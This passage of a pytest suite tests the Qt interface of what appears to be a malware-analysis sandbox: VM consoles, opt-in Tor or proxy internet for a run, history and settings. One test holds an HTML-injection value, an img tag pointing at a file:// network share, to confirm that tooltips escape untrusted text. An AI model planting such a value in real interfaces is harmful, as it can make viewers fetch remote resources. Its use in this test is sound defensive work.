    page._show_controls(False)  # the run ended
    assert not page.vm_screen.isVisibleTo(win) and page.left_column.isVisibleTo(win)
    assert page.tracker.isVisibleTo(win)


def test_console_draws_the_screen_of_a_vm_without_a_window(gui, monkeypatch):
    app, ctx, win = gui
    page, opened = win.pages["vms"], []
    monkeypatch.setattr(page, "_selected", lambda: "mock-ubuntu")

    async def open_gui(name):
        opened.append(name)
        return True

    async def endpoint(name):
        return {"host": "127.0.0.1", "port": 1}  # nothing listens: the screen says so

    monkeypatch.setattr(ctx.backend, "open_gui", open_gui)
    page._act("console")  # the mock backend has no screen to draw: an outside viewer, as before
    assert pump(app, lambda: opened == ["mock-ubuntu"])
    monkeypatch.setattr(ctx.backend, "vnc_endpoint", endpoint)
    page._act("console")
    assert pump(app, lambda: getattr(page, "screen_dialog", None) is not None)
    assert pump(app, lambda: "closed" in page.screen_dialog.screen_view.message)
    assert opened == ["mock-ubuntu"] and "mock-ubuntu" in page.screen_dialog.windowTitle()
    page.screen_dialog.close()


def test_the_real_internet_is_confirmed_and_chosen_for_one_run(gui, tmp_path, monkeypatch):
    from yemu.core.internet import Internet

    app, ctx, win = gui
    page, asked = win.pages["analyze"], []
    answer = QtWidgets.QMessageBox.StandardButton.No
    monkeypatch.setattr(widgets.MessageBox, "question", lambda *a: asked.append(a[2]) or answer)
    monkeypatch.setattr(widgets.MessageBox, "warning", lambda *a: asked.append(a[2]))

    async def fine(self):
        pass

    monkeypatch.setattr(Internet, "check_exit", fine)
    sample = tmp_path / "a.sh"
    sample.write_text("#!/bin/sh\n", encoding="utf-8")
    page.set_sample(str(sample))
    page.run_for.setValue(5)
    assert page.internet.currentData() == ""  # the fake internet unless chosen
    page.internet.setCurrentIndex(page.internet.findData("proxy"))
    page.start()
    assert "set [internet].proxy first" in asked.pop() and not ctx.analysis_running
    page.internet.setCurrentIndex(page.internet.findData("tor"))
    page.start()
    assert "real servers" in asked.pop() and not ctx.analysis_running  # answered No
    answer = QtWidgets.QMessageBox.StandardButton.Yes
    page.start()
    # while it runs, the page says what the sample has
    assert ctx.analysis_running and not page.cut_btn.isHidden()
    assert page.internet.currentData() == "tor" and not page.internet.isEnabled()
    assert pump(app, lambda: page.orch.internet is not None)
    page.cut_btn.click()
    assert pump(app, lambda: page.orch.internet.closed == "you stopped it")
    assert pump(app, lambda: not ctx.analysis_running, 60) and page.cut_btn.isHidden()
    assert page.internet.currentData() == "" and page.internet.isEnabled()  # never kept for the next run
    report = win.pages["report"]
    report.load(page.last_analysis_id)
    assert pump(app, lambda: "REAL, through Tor" in report.meta["Internet"].text())


def test_a_finished_run_squeezes_nothing_at_the_default_size(gui, tmp_path):
    from PySide6.QtCore import Qt
    from PySide6.QtWidgets import QLabel

    app, ctx, win = gui
    page = win.pages["analyze"]
    page.result_card.show()
    page.result_title.setText("#1  dropper.sh")
    win.setAttribute(Qt.WidgetAttribute.WA_DontShowOnScreen)
    for height in (860, 680):
        win.resize(1320, height)
        win.show()
        pump(app, lambda: False, 0.3)
        cut = [w.text() for w in page.tracker.findChildren(QLabel) if w.height() < w.fontMetrics().height()]
        assert not cut and page.live.height() >= page.live.minimumHeight(), (height, cut)


def test_settings_saves_file_openers(gui, monkeypatch):
    app, ctx, win = gui
    page = win.pages["settings"]
    warnings = []
    monkeypatch.setattr(widgets.MessageBox, "warning", lambda *a, **k: warnings.append(a[2]))
    page._add_opener({"ext": "PDF", "os": "windows", "program": "reader.exe", "args": "/open {file}"})
    page.save()
    assert yemu_config.load()["analysis"]["openers"] == [
        {"ext": ".pdf", "os": "windows", "program": "reader.exe", "args": "/open {file}"}
    ]
    page._add_opener({"ext": ".pdf", "os": "windows", "program": "other.exe", "args": ""})
    page.save()  # the same type twice for one guest is refused, and nothing is saved
    assert warnings and "another opener" in warnings[0]
    assert len(yemu_config.load()["analysis"]["openers"]) == 1
    page.load()
    assert page.openers.rowCount() == 1


def test_a_reload_that_comes_back_late_does_not_replace_a_newer_one(gui, monkeypatch):
    import asyncio

    app, ctx, win = gui
    history = win.pages["history"]
    real = ctx.db.get_recent_analyses
    calls = []

    async def reload(*a, **k):
        calls.append(1)
        if len(calls) == 1:  # the older reload: slow, and from before the analysis existed
            await asyncio.sleep(0.5)
            return []
        return [{"id": 7, "filename": "newer.exe", "verdict": "clean", "threat_score": 0, "status": "completed"}]

    monkeypatch.setattr(ctx.db, "get_recent_analyses", reload)
    history.refresh()
    history.refresh()
    assert pump(app, lambda: history.model.rowCount() == 1)
    time.sleep(0.7)  # the older reload comes back now
    assert pump(app, lambda: False, 0.3) is False
    assert history.model.rowCount() == 1 and history.model.item(0, 1).text() == "newer.exe"  # it was dropped
    assert len(calls) == 2 and not history.loading
    monkeypatch.setattr(ctx.db, "get_recent_analyses", real)


def test_a_result_is_never_delivered_inside_bridge_call(gui):
    import concurrent.futures

    app, ctx, _ = gui
    seen = []

    class Done:  # a task that has finished before submit() attaches its callback
        def submit(self, coro, on_done=None):
            coro.close()
            future = concurrent.futures.Future()
            future.set_result(42)
            on_done(future.result(), None)
            return future

    real, ctx.bridge.runner = ctx.bridge.runner, Done()
    try:

        async def work():
            return 42

        ctx.bridge.call(work(), seen.append)
        assert seen == []  # the caller finishes first, then the result arrives on the next pass of the event loop
        assert pump(app, lambda: seen == [42])
    finally:
        ctx.bridge.runner = real


def test_untrusted_text_is_never_html_in_tooltips_and_paths(qapp):
    evil = '<img src="file://host/share/x.png">\n& more'
    tip = widgets.plain_tip(evil)
    assert "<img" not in tip and "&lt;img" in tip and "<br>&amp; more" in tip and widgets.plain_tip("") == ""
    path = widgets.PathLabel(evil)
    assert path.textFormat() == QtCore.Qt.TextFormat.PlainText and path.toolTip() == tip


def _mock_run(app, ctx, win, tmp_path, text="echo hi\n"):
    page = win.pages["analyze"]
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    sample = tmp_path / "a.sh"
    sample.write_text(text, encoding="utf-8")
    page.set_sample(str(sample))
    page.start()
    return page


def test_history_deletes_the_selected_analyses(gui, tmp_path, monkeypatch):
    app, ctx, win = gui
    history = win.pages["history"]
    _mock_run(app, ctx, win, tmp_path)
    assert pump(app, lambda: not ctx.analysis_running, 60)
    win.show_page("history")
    assert pump(app, lambda: not history.loading and history.model.rowCount() == 1)
    history.search.setText("nomatch")
    assert history.stack.currentIndex() == 2
    history.search.clear()
    assert history.stack.currentIndex() == 0 and not history.delete_btn.isEnabled()
    history.table.selectRow(0)
    assert history.delete_btn.isEnabled()
    answer = [QtWidgets.QMessageBox.StandardButton.No]
    monkeypatch.setattr(widgets.MessageBox, "question", lambda *a, **k: answer[0])
    history.delete_selected()
    assert history.model.rowCount() == 1
    answer[0] = QtWidgets.QMessageBox.StandardButton.Yes
    history.delete_selected()
    assert pump(app, lambda: not history.loading and history.model.rowCount() == 0)
    assert history.stack.currentIndex() == 1


def test_a_report_can_be_left_by_its_own_nav_item(gui):
    app, ctx, win = gui
    win.show_page("history")
    win.stack.setCurrentWidget(win.pages["report"])
    win.nav.itemClicked.emit(win.nav.item(1))
    assert win.stack.currentWidget() is win.pages["history"]


def test_the_environment_is_fixed_during_a_run(gui, tmp_path):
    app, ctx, win = gui
    page = _mock_run(app, ctx, win, tmp_path)
    assert ctx.analysis_running
    assert not any(w.isEnabled() for w in (page.drop, page.vm_combo, page.snap_combo, page.run_for, page.fetch_btn))
    assert pump(app, lambda: not ctx.analysis_running, 60)
    assert all(w.isEnabled() for w in (page.drop, page.vm_combo, page.snap_combo, page.run_for))


def test_quitting_during_a_run_powers_the_vm_off_first(gui, tmp_path, monkeypatch):
    app, ctx, win = gui
    stopped = []
    stop_vm = ctx.backend.stop_vm

    async def stop(name):
        stopped.append(name)
        return await stop_vm(name)

    monkeypatch.setattr(ctx.backend, "stop_vm", stop)
    closed = []
    monkeypatch.setattr(
        ctx, "shutdown", lambda real=ctx.shutdown: (closed.append(1), real())[1] if not closed else None
    )
    monkeypatch.setattr(widgets.MessageBox, "question", lambda *a, **k: QtWidgets.QMessageBox.StandardButton.Yes)
    page = win.pages["analyze"]
    page.run_for.setValue(600)
    _mock_run(app, ctx, win, tmp_path)
    win.close()
    assert not closed and pump(app, lambda: bool(closed), 60)
    assert stopped and not ctx.analysis_running


def test_quitting_with_an_unsaved_rule_asks_first(gui, monkeypatch):
    app, ctx, win = gui
    asked = []
    monkeypatch.setattr(
        widgets.MessageBox, "question", lambda *a, **k: asked.append(a[1]) or QtWidgets.QMessageBox.StandardButton.No
    )
    win.show()
    win.pages["rules"].dirty = True
    assert not win.close() and asked == ["Unsaved changes"]
    win.pages["rules"].dirty = False


def test_freesize_takes_the_file_the_limit_refused(gui, tmp_path):
    app, ctx, win = gui
    page = win.pages["analyze"]
    assert pump(app, lambda: page.snap_combo.currentText() == "clean-baseline")
    ctx.config["analysis"]["max_sample_mb"] = 1
    ctx.config_changed.emit()
    assert "up to 1 MB" in page.freesize.toolTip()
    sample = tmp_path / "big.bin"
    sample.write_bytes(b"x" * (2 << 20))
    page.set_sample(str(sample))
    assert not page.start_btn.isEnabled() and "Press Freesize" in page.file_meta.text()
    page.freesize.click()
    assert page.start_btn.isEnabled() and "any size are taken" in page.freesize.toolTip()
    page.start()
    assert pump(app, lambda: not ctx.analysis_running, 60)
    assert page.orch is None or page.orch.config["analysis"]["max_sample_mb"] == 0
    assert "Verdict" in page.log.toPlainText() and ctx.config["analysis"]["max_sample_mb"] == 1
    page.freesize.click()
    assert not page.start_btn.isEnabled()


def test_create_vm_sizes_come_from_a_list_or_your_own_value(gui):
    app, ctx, win = gui
    from yemu.core.provisioning import recommended
    from yemu.gui.pages.vms import CreateVMDialog

    dialog = CreateVMDialog(ctx, win)
    assert (dialog.ram.value(), dialog.cpus.value(), dialog.disk.value()) == recommended("ubuntu")
    assert dialog.ram.combo.currentText() == "3 GB (recommended)" and dialog.ram.box.isHidden()
    dialog.ram.combo.setCurrentIndex(dialog.ram.combo.count() - 1)
    assert dialog.ram.combo.currentText() == "Custom" and not dialog.ram.box.isHidden()
    assert dialog.ram.value() == 3072  # starts from the last pick
    dialog.ram.box.setValue(5000)
    assert dialog.ram.value() == 5000
    dialog.distro.setCurrentIndex(dialog.distro.findData("windows"))
    assert (dialog.ram.value(), dialog.cpus.value(), dialog.disk.value()) == recommended("windows")
    assert "128 GB" in dialog.disk_note.text() and dialog.ram.box.isHidden()
    dialog.deleteLater()
